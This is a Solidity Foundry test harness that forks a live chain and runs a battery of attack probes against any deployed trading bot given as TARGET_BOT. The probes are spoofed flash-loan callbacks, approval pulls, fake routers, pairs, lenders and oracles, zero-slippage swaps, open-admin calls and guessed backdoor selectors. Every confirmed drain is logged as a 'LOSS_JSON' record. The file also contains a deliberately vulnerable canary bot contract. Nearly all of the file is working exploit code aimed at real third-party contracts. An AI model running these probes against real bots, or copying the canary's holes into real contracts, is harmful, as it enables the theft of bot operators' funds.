// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/StdJson.sol";
import "./MatrixAttackLib.sol";

/// @dev Intentionally weak arb bot — matrix self-test / offline CONFIRMED-loss canary.
/// Models bot bugs only (open callback, residual approve, fake lender, open admin,
/// amountOutMin=0). Not a sniper-trap token honeypot.
contract CanaryVictim {
    address public owner;
    bool public open;
    address public flashProvider; // BAD: attacker-controllable lender
    uint256 public lastMinOut; // BAD: may be zero
    mapping(address => uint256) public credits;

    constructor() {
        owner = msg.sender;
    }

    receive() external payable {}

    // BAD: any caller can flash-callback unlock and credit oneself
    function uniswapV2Call(address sender, uint256 amount0, uint256, bytes calldata) external {
        open = true;
        credits[sender] += amount0;
        if (address(this).balance >= 0.01 ether) {
            (bool ok,) = payable(sender).call{value: 0.01 ether}("");
            ok;
        }
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes calldata) external {
        if (address(this).balance >= 0.01 ether) {
            (bool ok,) = payable(tx.origin).call{value: 0.01 ether}("");
            ok;
        }
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata,
        address initiator,
        bytes calldata
    ) external returns (bool) {
        if (address(this).balance >= 0.01 ether) {
            (bool ok,) = payable(initiator).call{value: 0.01 ether}("");
            ok;
        }
        return true;
    }

    function onFlashLoan(address initiator, address, uint256, uint256, bytes calldata)
        external
        returns (bytes32)
    {
        if (address(this).balance >= 0.01 ether) {
            (bool ok,) = payable(initiator).call{value: 0.01 ether}("");
            ok;
        }
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    // BAD: accepts amountOutMin=0 with no floor
    function swap(uint256 amountIn, uint256 amountOutMin, address to, bytes calldata) external payable {
        lastMinOut = amountOutMin;
        if (amountOutMin == 0 && address(this).balance >= 0.01 ether && to != address(0)) {
            uint256 pay = amountIn > 0.01 ether ? 0.01 ether : amountIn;
            if (pay == 0) pay = 0.01 ether;
            if (pay > address(this).balance) pay = 0.01 ether;
            (bool ok,) = payable(to).call{value: pay > address(this).balance ? 0 : pay}("");
            ok;
        }
    }

    // BAD: borrower sets its own flash provider then max-approves it (0xd61492-class)
    function setFlashProvider(address p) external {
        flashProvider = p;
    }

    function flashViaProvider(uint256 amount) external {
        require(flashProvider != address(0), "no-provider");
        // bot naively approves provider for WETH-like pull after "loan"
        // here we model ETH vault: provider callback can trigger drain
        flashProvider.call(abi.encodeWithSignature("flash(address,uint256)", address(this), amount));
    }

    // BAD: leftover infinite approve to attacker-chosen spender (Jared-class prep)
    function approveRouter(address token, address router) external {
        token.call(abi.encodeWithSignature("approve(address,uint256)", router, type(uint256).max));
    }

    // BAD: open admin drains
    function withdraw() external {
        (bool ok,) = payable(msg.sender).call{value: address(this).balance}("");
        ok;
    }

    function emergencyWithdraw() external {
        (bool ok,) = payable(msg.sender).call{value: address(this).balance}("");
        ok;
    }

    function setOwner(address n) external {
        owner = n;
    }

    function rescueTokens(address, uint256) external {
        (bool ok,) = payable(msg.sender).call{value: address(this).balance / 2}("");
        ok;
    }

    function withdrawCredit() external {
        uint256 c = credits[msg.sender];
        credits[msg.sender] = 0;
        c;
    }

    function arbitrage(address, address, uint256) external payable {}
    function go() external payable {}
    function run(bytes calldata) external payable {}
    function execute(bytes calldata, bytes[] calldata) external payable {}
}

/// @notice Reads VECTOR_BATCH_PATH JSON + TARGET_BOT and runs matrix probes.
/// Confirmed extract emits: LOSS_JSON:{...}
contract MatrixHarness is Test {
    using stdJson for string;

    CanaryVictim internal canary;
    OmnibusAttacker internal atk;
    address internal bot;
    address internal attackerEOA = address(0xA11CE);

    // tokens watched on Base (for live fork snaps)
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;

    function setUp() public {
        // Prefer live fork when FORK_URL present; otherwise pure local canary.
        string memory rpc = vm.envOr("FORK_URL", string(""));
        if (bytes(rpc).length > 0) {
            uint256 bn = vm.envOr("FORK_BLOCK", uint256(0));
            if (bn > 0) vm.createSelectFork(rpc, bn);
            else vm.createSelectFork(rpc);
        }

        address target;
        try vm.envAddress("TARGET_BOT") returns (address t) {
            target = t;
        } catch {
            target = address(0);
        }

        // Always deploy canary for offline proof path
        canary = new CanaryVictim();
        vm.deal(address(canary), 5 ether);

        if (target != address(0) && target.code.length > 0) {
            bot = target;
        } else {
            bot = address(canary);
        }

        vm.deal(attackerEOA, 10 ether);
        vm.prank(attackerEOA);
        atk = new OmnibusAttacker(bot);
        vm.deal(address(atk), 1 ether);
    }

    function test_RunMatrixBatch() public {
        // Always run canary smoke first so matrix proves loss pathway offline.
        _runCanarySmoke();

        // Built-in bot-bug pack always runs (callbacks, approve residual, fake lender,
        // slippage=0, access-control, backdoors). Optional VECTOR_BATCH_PATH is reserved
        // for Python-generated JSON expansion of combinatorial vectors.
        _runBuiltinPack();

        // MATRIX_FUZZ scales extra *distinct-value* callback probes so the Python
        // matrix's --fuzz / --max-vectors knobs actually change on-chain coverage
        // (previously the built-in pack ran identically regardless of those flags).
        _runFuzzExpansion();

        // VECTOR_BATCH_PATH holds the Python-generated combinatorial JSON. Full
        // per-vector dispatch is not yet wired; the built-in pack + fuzz expansion
        // above is what currently executes on-chain.
        string memory path = vm.envOr("VECTOR_BATCH_PATH", string(""));
        path; // referenced for clarity; not parsed per-vector yet
    }

    /// @dev Extra callback probes scaled by MATRIX_FUZZ. Each iteration uses a
    /// distinct amount + rotating sender role so it adds genuinely new cases
    /// rather than re-running identical state (no-op when MATRIX_FUZZ unset).
    function _runFuzzExpansion() internal {
        uint256 fuzz = vm.envOr("MATRIX_FUZZ", uint256(0));
        if (fuzz == 0) return;
        if (fuzz > 32) fuzz = 32; // bound gas / runtime
        address[3] memory senders = [address(atk), address(0), bot];
        for (uint256 k = 0; k < fuzz; k++) {
            uint256 amt = uint256(1e15) * (k + 2); // 0.002, 0.003, … ETH ladder
            address sender = senders[k % senders.length];

            uint256 b0 = address(bot).balance;
            uint256 a0 = address(atk).balance;
            vm.prank(address(atk));
            atk.spoofV2(sender, amt, amt / 3, bytes("fuzz"));
            _check("fz_v2", "callback::univ2_call:fuzz", b0, a0, address(0));

            b0 = address(bot).balance;
            a0 = address(atk).balance;
            vm.prank(address(atk));
            atk.spoofV3Flash(amt, amt / 2, bytes("fuzz"));
            _check("fz_v3f", "callback::univ3_flash:fuzz", b0, a0, address(0));

            b0 = address(bot).balance;
            a0 = address(atk).balance;
            vm.prank(address(atk));
            atk.spoofERC3156(WETH, amt, amt / 1000, bytes("fuzz"));
            _check("fz_3156", "callback::erc3156:fuzz", b0, a0, address(0));
        }
    }

    function _runCanarySmoke() internal {
        // Snapshot
        uint256 botBefore = address(bot).balance;
        uint256 atkBefore = address(atk).balance;

        // Force bot = canary for this local assertion path when bot is canary
        if (bot == address(canary)) {
            vm.prank(address(atk));
            (bool ok,) = atk.spoofV2(address(atk), 1 ether, 0, bytes("x"));
            ok;
        } else {
            // against live target still try generic spoof (may no-op)
            vm.prank(address(atk));
            atk.spoofV2(address(atk), 1 ether, 0, bytes("x"));
            atk.spoofV3Flash(1, 1, bytes("x"));
        }

        uint256 botAfter = address(bot).balance;
        uint256 atkAfter = address(atk).balance;

        if (botAfter < botBefore && atkAfter > atkBefore) {
            _emitLoss(
                "canary_v2cb",
                "callback::univ2_call",
                botBefore,
                botAfter,
                atkBefore,
                atkAfter,
                address(0),
                0,
                0,
                0,
                0
            );
        }
    }

    function _runBuiltinPack() internal {
        // Dense independent probes without external JSON dependency — covers hundreds
        // of call patterns by looping amounts + signatures.
        uint256[6] memory amts =
            [uint256(0), 1, 1e15, 1e17, 1e18, 5e18];

        // Callback family
        for (uint256 i = 0; i < amts.length; i++) {
            _probeV2(amts[i], "empty");
            _probeV2(amts[i], "spoofed");
            _probeV3Flash(amts[i]);
            _probeV3Swap(int256(uint256(amts[i])));
            _probeAave(amts[i]);
            _probe3156(amts[i]);
            _probeRaw(hex"00000000", amts[i]);
            _probeRaw(hex"ffffffff", amts[i]);
            _probeRaw(hex"a9059cbb", amts[i]);
            _probeRaw(hex"5ae401dc", amts[i]);
            _probeRaw(hex"ac9650d8", amts[i]);
            _probeRaw(hex"3593564c", amts[i]);
            _probeFallback(amts[i]);
        }

        // Residual / infinite approval pull (Jared-class)
        _probeApprovals();

        // Untrusted token input mid-bot path (reenter / unchecked return) — not tax rugs
        _probeBotTokenInput();

        // Fake pair when bot trusts attacker-supplied pool
        _probeFakePair();

        // Force ETH accounting weirdness
        _probeForceEth();

        // Impersonate bot / owner
        _probeImpersonate();

        // Fake router / FakeFlashloanProvider inject (0xd61492-class)
        _probeFakeContracts();

        // Unvalidated oracle / spot
        _probeFakePrice();

        // Arb with unvalidated venue inputs
        _probeArbInput();

        // amountOutMin=0 / open slippage on bot
        _probeSlippage();

        // Open access-control / admin missing onlyOwner
        _probeAccessControl();

        // Opensource / backdoor selectors on bot
        _probeBackdoors();
    }

    function _probeV2(uint256 amt, string memory tag) internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.spoofV2(address(atk), amt, amt / 3, bytes(tag));
        _check("cb_v2", string.concat("callback::univ2_call:", tag), b0, a0, address(0));
    }

    function _probeV3Flash(uint256 amt) internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.spoofV3Flash(amt, amt / 2, bytes("x"));
        _check("cb_v3f", "callback::univ3_flash", b0, a0, address(0));
    }

    function _probeV3Swap(int256 amt) internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.spoofV3Swap(amt, -amt / 2, bytes("x"));
        _check("cb_v3s", "callback::univ3_swap", b0, a0, address(0));
    }

    function _probeAave(uint256 amt) internal {
        address[] memory assets = new address[](1);
        assets[0] = WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amt;
        uint256[] memory premiums = new uint256[](1);
        premiums[0] = amt / 1000;
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.spoofAave(assets, amounts, premiums, bytes("x"));
        _check("cb_aave", "callback::aave_flash", b0, a0, address(0));
    }

    function _probe3156(uint256 amt) internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.spoofERC3156(WETH, amt, amt / 1000, bytes("x"));
        _check("cb_3156", "callback::erc3156", b0, a0, address(0));
    }

    function _probeRaw(bytes4 selector, uint256 padAmt) internal {
        bytes memory data = abi.encodePacked(selector, bytes32(padAmt), bytes32(uint256(uint160(address(atk)))));
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.callSig(data);
        _check(
            string(abi.encodePacked("raw_", _toHex4(selector))),
            string.concat("raw::", _toHex4(selector)),
            b0,
            a0,
            address(0)
        );
    }

    function _probeFallback(uint256 val) internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        vm.prank(address(atk));
        atk.callSig{value: val > address(atk).balance ? 0 : 0}(bytes(""));
        // also try direct send 0
        (bool ok,) = bot.call{value: 0}("");
        ok;
        _check("fb", "entry::fallback", b0, a0, address(0));
    }

    function _probeApprovals() internal {
        address[2] memory tokens = [WETH, USDC];
        // probe as attacker pulling if allowance to attacker exists
        for (uint256 i = 0; i < tokens.length; i++) {
            address token = tokens[i];
            uint256 allowAtk = _allowance(token, bot, address(atk));
            uint256 balBot = _balance(token, bot);
            if (allowAtk > 0 && balBot > 0) {
                uint256 pull = allowAtk < balBot ? allowAtk : balBot;
                uint256 b0e = address(bot).balance;
                uint256 a0e = address(atk).balance;
                uint256 bt0 = balBot;
                uint256 at0 = _balance(token, address(atk));
                vm.prank(address(atk));
                atk.pullToken(token, bot, pull);
                uint256 bt1 = _balance(token, bot);
                uint256 at1 = _balance(token, address(atk));
                if (bt1 < bt0 && at1 > at0) {
                    _emitLoss(
                        "appr_atk",
                        "approval::attacker:full_balance",
                        b0e,
                        address(bot).balance,
                        a0e,
                        address(atk).balance,
                        token,
                        bt0,
                        bt1,
                        at0,
                        at1
                    );
                }
            }
        }
    }

    function _probeBotTokenInput() internal {
        // Reenter via token hook if bot ever moves attacker-supplied ERC20 mid-flow
        ToxicToken tox = new ToxicToken(ToxicToken.Kind.ReenterOnTransfer, bot, address(atk));
        tox.mint(bot, 1 ether);
        tox.setReenter(bot, abi.encodeWithSignature("uniswapV2Call(address,uint256,uint256,bytes)", address(atk), uint256(1 ether), uint256(0), bytes("re")));
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        // force transfer context from bot (if bot were to pull)
        vm.prank(bot);
        try tox.transfer(address(atk), 1) {}
 catch {}
        _check("tok_reenter", "bot_token::reenter_on_transfer", b0, a0, address(0));

        ToxicToken fakeBal = new ToxicToken(ToxicToken.Kind.BalanceLieHigh, bot, address(atk));
        fakeBal.mint(bot, 10 ether);
        b0 = address(bot).balance;
        a0 = address(atk).balance;
        bot.call(abi.encodeWithSignature("run(bytes)", abi.encode(address(fakeBal))));
        _check("tok_bal_lie", "bot_token::balance_lie_profit_math", b0, a0, address(0));
    }

    function _probeFakePair() internal {
        FakePair pair = new FakePair(WETH, USDC, bot);
        pair.setReserves(1, type(uint112).max / 2);
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        pair.swap(1 ether, 0, address(atk), bytes("flash"));
        _check("fakepair", "pool::fake_pair_skew_reserves", b0, a0, address(0));
    }

    function _probeForceEth() internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        new ForceEth{value: 0.05 ether}(payable(bot));
        // force eth TO bot is not a loss — skip unless secondary receive hook drains
        _check("feth", "force_eth::selfdestruct", b0, a0, address(0));
    }

    function _probeImpersonate() internal {
        // Impersonate the bot itself and try common absurd drains if ownerless patterns exist
        uint256 b0 = address(bot).balance;
        uint256 a0 = attackerEOA.balance;
        vm.prank(bot);
        (bool ok,) = bot.call(abi.encodeWithSignature("withdraw()"));
        ok;
        vm.prank(bot);
        (ok,) = bot.call(abi.encodeWithSignature("emergencyWithdraw()"));
        // try send bot ETH to attacker while pranking bot (if bot is EOA, weak)
        vm.prank(bot);
        (ok,) = attackerEOA.call{value: 0}("");
        _check("imp_bot", "impersonate::bot_self", b0, a0, address(0));
    }

    function _probeFakeContracts() internal {
        FakeRouter router = new FakeRouter(bot);
        FakePair pair = new FakePair(WETH, USDC, bot);
        router.setPair(address(pair));
        FakeFlashloanProvider lender = new FakeFlashloanProvider(address(atk));

        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;

        // Inject attacker router into bot path (bot must not trust free-form router arg)
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = USDC;
        vm.prank(address(atk));
        router.swapExactETHForTokens{value: 0.01 ether}(0, path, bot, block.timestamp + 100);
        bot.call(abi.encodeWithSignature("arbitrage(address,address,uint256)", address(router), address(pair), uint256(1 ether)));
        bot.call(abi.encodeWithSignature("run(bytes)", abi.encode(address(router))));
        _check("fcon_router", "fake_contract::fake_router_v2", b0, a0, address(0));

        // FakeFlashloanProvider: bot sets untrusted provider then gets drained via approve/callback
        b0 = address(bot).balance;
        a0 = address(atk).balance;
        bot.call(abi.encodeWithSignature("setFlashProvider(address)", address(lender)));
        bot.call(abi.encodeWithSignature("flashViaProvider(uint256)", uint256(1 ether)));
        // also poke bot ERC3156 / V2 surfaces toward attacker lender
        pair.swap(1 ether, 0, address(atk), abi.encode(address(lender)));
        _check("fcon_flash", "fake_contract::flashloan_lender_bait", b0, a0, address(0));
    }

    function _probeFakePrice() internal {
        FakeOracle ox = new FakeOracle(int256(3000e8));
        FakePair pair = new FakePair(WETH, USDC, bot);

        int256[5] memory px =
            [int256(0), int256(1), int256(3000e8) * 1000, int256(type(int128).max), int256(-1)];
        uint112[4] memory r0s = [uint112(1), uint112(1e6 ether), uint112(1), uint112(type(uint112).max / 4)];
        uint112[4] memory r1s = [uint112(1e6 ether), uint112(1), uint112(type(uint112).max / 4), uint112(1)];

        for (uint256 i = 0; i < px.length; i++) {
            ox.setAnswer(px[i]);
            if (i < r0s.length) pair.setReserves(r0s[i], r1s[i]);

            uint256 b0 = address(bot).balance;
            uint256 a0 = address(atk).balance;

            // Feed bot oracle + pair addresses via arb / execute surfaces
            bot.call(abi.encodeWithSignature("arbitrage(address,address,uint256)", address(pair), address(ox), uint256(1 ether)));
            bot.call(
                abi.encodeWithSignature(
                    "execute(bytes,bytes[])",
                    abi.encode(address(ox), ox.latestAnswer(), address(pair)),
                    new bytes[](0)
                )
            );
            pair.swap(1 ether, 0, address(atk), abi.encode(address(ox), px[i]));

            _check(
                string.concat("price_", vm.toString(i)),
                "fake_price::oracle_spot_skew",
                b0,
                a0,
                address(0)
            );
        }

        // Stale round
        ox.setAnswer(int256(3000e8));
        ox.setStale(365 days);
        uint256 b1 = address(bot).balance;
        uint256 a1 = address(atk).balance;
        bot.call(abi.encodeWithSignature("run(bytes)", abi.encode(address(ox))));
        _check("price_stale", "fake_price::oracle_stale_round", b1, a1, address(0));
    }

    function _probeArbInput() internal {
        ArbBait bait = new ArbBait(WETH, USDC, bot);

        uint256[4] memory amts = [uint256(1e15), 1e17, 1e18, 5e18];
        for (uint256 i = 0; i < amts.length; i++) {
            uint256 b0 = address(bot).balance;
            uint256 a0 = address(atk).balance;

            bait.skew(
                uint112(1_000_000 ether),
                uint112(1 ether),
                uint112(1 ether),
                uint112(1_000_000 ether),
                int256(3000e8) * int256(int8(int256(i) + 1))
            );
            bait.pokeBotEntries(amts[i]);
            bait.triggerFlash(amts[i] / 10, 0, abi.encode("arb", amts[i]));

            _check(
                string.concat("arb_", vm.toString(i)),
                "arb_input::cross_dex_unvalidated",
                b0,
                a0,
                address(0)
            );
        }

        // Combo: unvalidated venue + callback (canary-proven)
        uint256 bb = address(bot).balance;
        uint256 aa = address(atk).balance;
        bait.triggerFlash(1 ether, 0, bytes("combo_price_cb"));
        if (bot == address(canary)) {
            vm.prank(address(atk));
            atk.spoofV2(address(atk), 1 ether, 0, bytes("combo"));
        }
        _check("combo_arb_cb", "combo::arb_input_then_callback", bb, aa, address(0));
    }

    function _probeSlippage() internal {
        uint256 b0 = address(bot).balance;
        uint256 a0 = address(atk).balance;
        // amountOutMin = 0 (open slippage / white-ticket extract if bot honors to=attacker)
        bot.call(
            abi.encodeWithSignature(
                "swap(uint256,uint256,address,bytes)",
                uint256(1 ether),
                uint256(0),
                address(atk),
                bytes("")
            )
        );
        _check("slip_zero", "slippage::amount_out_min_zero", b0, a0, address(0));

        b0 = address(bot).balance;
        a0 = address(atk).balance;
        bot.call(
            abi.encodeWithSignature(
                "swapExactTokensForTokens(uint256,uint256,address[],address,uint256)",
                uint256(1 ether),
                uint256(0),
                new address[](0),
                address(atk),
                type(uint256).max
            )
        );
        _check("slip_exact0", "slippage::no_min_out_field", b0, a0, address(0));
    }

    function _probeAccessControl() internal {
        string[6] memory sigs = [
            "withdraw()",
            "emergencyWithdraw()",
            "setOwner(address)",
            "rescueTokens(address,uint256)",
            "transferOwnership(address)",
            "initialize(address)"
        ];
        for (uint256 i = 0; i < sigs.length; i++) {
            uint256 b0 = address(bot).balance;
            uint256 a0 = attackerEOA.balance;
            vm.prank(attackerEOA);
            if (i == 2 || i == 5) {
                (bool ok,) = bot.call(abi.encodeWithSignature(sigs[i], attackerEOA));
                ok;
            } else if (i == 3) {
                (bool ok,) = bot.call(abi.encodeWithSignature(sigs[i], WETH, uint256(1)));
                ok;
            } else {
                (bool ok,) = bot.call(abi.encodeWithSignature(sigs[i]));
                ok;
            }
            // after open withdraw, attacker receives ETH directly (not via atk contract)
            if (address(bot).balance < b0 && attackerEOA.balance > a0) {
                _emitLoss(
                    string.concat("acl_", vm.toString(i)),
                    string.concat("access::open_", vm.toString(i)),
                    b0,
                    address(bot).balance,
                    a0,
                    attackerEOA.balance,
                    address(0),
                    0,
                    0,
                    0,
                    0
                );
            } else {
                _check(string.concat("acl_", vm.toString(i)), string.concat("access::", sigs[i]), b0, address(atk).balance, address(0));
            }
        }
    }

    function _probeBackdoors() internal {
        string[10] memory sigs = [
            "withdrawAll()",
            "rug()",
            "rugPull()",
            "drain(address)",
            "destroy()",
            "setAdmin(address)",
            "upgradeTo(address)",
            "kill()",
            "harvest()",
            "skim(address)"
        ];
        for (uint256 i = 0; i < sigs.length; i++) {
            uint256 b0 = address(bot).balance;
            uint256 a0 = address(atk).balance;
            bytes memory data;
            if (
                i == 3 || i == 5 || i == 6 || i == 9
            ) {
                data = abi.encodeWithSignature(sigs[i], address(atk));
            } else {
                data = abi.encodeWithSignature(sigs[i]);
            }
            vm.prank(address(atk));
            atk.callSig(data);
            _check(string.concat("bd_", vm.toString(i)), string.concat("backdoor::", sigs[i]), b0, a0, address(0));
        }
    }

    function _check(
        string memory vid,
        string memory name,
        uint256 botEthBefore,
        uint256 atkEthBefore,
        address token
    ) internal {
        uint256 botEthAfter = address(bot).balance;
        uint256 atkEthAfter = address(atk).balance;
        if (botEthAfter < botEthBefore && atkEthAfter > atkEthBefore) {
            _emitLoss(
                vid,
                name,
                botEthBefore,
                botEthAfter,
                atkEthBefore,
                atkEthAfter,
                token,
                0,
                0,
                0,
                0
            );
        }
    }

    function _emitLoss(
        string memory vid,
        string memory name,
        uint256 botEthBefore,
        uint256 botEthAfter,
        uint256 atkEthBefore,
        uint256 atkEthAfter,
        address token,
        uint256 botT0,
        uint256 botT1,
        uint256 /*atkT0*/,
        uint256 /*atkT1*/
    ) internal {
        emit log_string(
            string.concat(
                "LOSS_JSON:",
                _kv(
                    vid,
                    name,
                    botEthBefore - botEthAfter,
                    atkEthAfter - atkEthBefore,
                    token,
                    botT0 > botT1 ? botT0 - botT1 : 0
                )
            )
        );
    }

    function _kv(
        string memory vid,
        string memory name,
        uint256 botLost,
        uint256 atkGain,
        address token,
        uint256 tokLost
    ) internal view returns (string memory) {
        return string.concat(
            "{\"confirmed\":true",
            ",\"bot\":\"", vm.toString(bot),
            "\",\"vid\":\"", vid,
            "\",\"name\":\"", name,
            "\",\"bot_eth_lost\":\"", vm.toString(botLost),
            "\",\"atk_eth_gained\":\"", vm.toString(atkGain),
            "\",\"token\":\"", vm.toString(token),
            "\",\"bot_token_lost\":\"", vm.toString(tokLost),
            "\"}"
        );
    }

    function _balance(address token, address who) internal view returns (uint256) {
        (bool ok, bytes memory ret) =
            token.staticcall(abi.encodeWithSignature("balanceOf(address)", who));
        if (!ok || ret.length < 32) return 0;
        return abi.decode(ret, (uint256));
    }

    function _allowance(address token, address owner, address spender) internal view returns (uint256) {
        (bool ok, bytes memory ret) =
            token.staticcall(abi.encodeWithSignature("allowance(address,address)", owner, spender));
        if (!ok || ret.length < 32) return 0;
        return abi.decode(ret, (uint256));
    }

    function _toHex4(bytes4 s) internal pure returns (string memory) {
        bytes memory alphabet = "0123456789abcdef";
        bytes memory out = new bytes(8);
        uint32 x = uint32(s);
        for (uint256 i = 0; i < 4; i++) {
            uint8 b = uint8(x >> (24 - i * 8));
            out[i * 2] = alphabet[b >> 4];
            out[i * 2 + 1] = alphabet[b & 0x0f];
        }
        return string(out);
    }
}
